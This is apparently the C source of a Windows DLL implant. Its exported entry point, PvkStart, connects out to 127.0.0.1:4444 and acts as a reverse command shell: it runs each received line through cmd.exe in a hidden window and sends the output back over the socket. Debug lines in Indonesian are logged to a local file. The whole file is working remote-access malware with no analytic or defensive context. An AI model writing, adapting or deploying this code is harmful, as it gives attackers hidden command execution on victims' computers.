#include <winsock2.h>
#include <windows.h>
static void lg(const char *s)
{
    HANDLE f = CreateFileA("C:\\tmp\\pavokwi\\rev2.txt", FILE_APPEND_DATA, FILE_SHARE_READ, 0, OPEN_ALWAYS, 0, 0);
    if (f != INVALID_HANDLE_VALUE) { DWORD w; WriteFile(f, s, lstrlenA(s), &w, 0); CloseHandle(f); }
}
__declspec(dllexport) BOOL WINAPI PvkStart(void *base, void *er)
{
    (void)base; (void)er;
    lg("h: masuk\r\n");
    WSADATA wd;
    int wr = WSAStartup(0x0202, &wd);
    { char q[64]; wsprintfA(q, "h: WSA=%d\r\n", wr); lg(q); }
    SOCKET s = WSASocketA(AF_INET, SOCK_STREAM, 0, 0, 0, WSA_FLAG_OVERLAPPED);
    { char q[64]; wsprintfA(q, "h: sock=%llx\r\n", (unsigned long long)s); lg(q); }
    if (s == INVALID_SOCKET) return FALSE;
    SetHandleInformation((HANDLE)s, HANDLE_FLAG_INHERIT, HANDLE_FLAG_INHERIT);
    struct sockaddr_in sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(4444);
    sa.sin_addr.s_addr = inet_addr("127.0.0.1");
    int rc = connect(s, (struct sockaddr *)&sa, sizeof sa);
    { char q[96]; wsprintfA(q, "h: connect=%d err=%d\r\n", rc, WSAGetLastError()); lg(q); }
    if (rc != 0) { closesocket(s); return FALSE; }
    send(s, "pvk connected\r\n", 15, 0);
    lg("h: banner\r\n");
    char buf[2048];
    for (;;) {
        int n = recv(s, buf, sizeof buf - 1, 0);
        if (n <= 0) break;
        buf[n] = 0;
        while (n > 0 && (buf[n-1] == '\r' || buf[n-1] == '\n')) buf[--n] = 0;
        if (!n) continue;
        if (!lstrcmpiA(buf, "exit")) { send(s, "bye\r\n", 5, 0); break; }
        lg("h: cmd masuk\r\n");
        char cl[2200];
        wsprintfA(cl, "cmd.exe /c %s", buf);
        STARTUPINFOA si = {0}; PROCESS_INFORMATION pi = {0};
        si.cb = sizeof si; si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdInput = si.hStdOutput = si.hStdError = INVALID_HANDLE_VALUE;
        SECURITY_ATTRIBUTES sa2 = { sizeof sa2, 0, TRUE };
        HANDLE rd, wr;
        CreatePipe(&rd, &wr, &sa2, 0);
        si.hStdOutput = wr; si.hStdError = wr;
        if (CreateProcessA(0, cl, 0, 0, TRUE, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
            CloseHandle(wr);
            WaitForSingleObject(pi.hProcess, 30000);
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
            DWORD got; char out[4096];
            while (ReadFile(rd, out, sizeof out, &got, 0) && got) send(s, out, got, 0);
        } else {
            char em[80]; wsprintfA(em, "[gagal %lu]\r\n", GetLastError()); send(s, em, lstrlenA(em), 0);
        }
        CloseHandle(rd);
        send(s, "\r\n", 2, 0);
    }
    closesocket(s);
    lg("h: tamat\r\n");
    return TRUE;
}
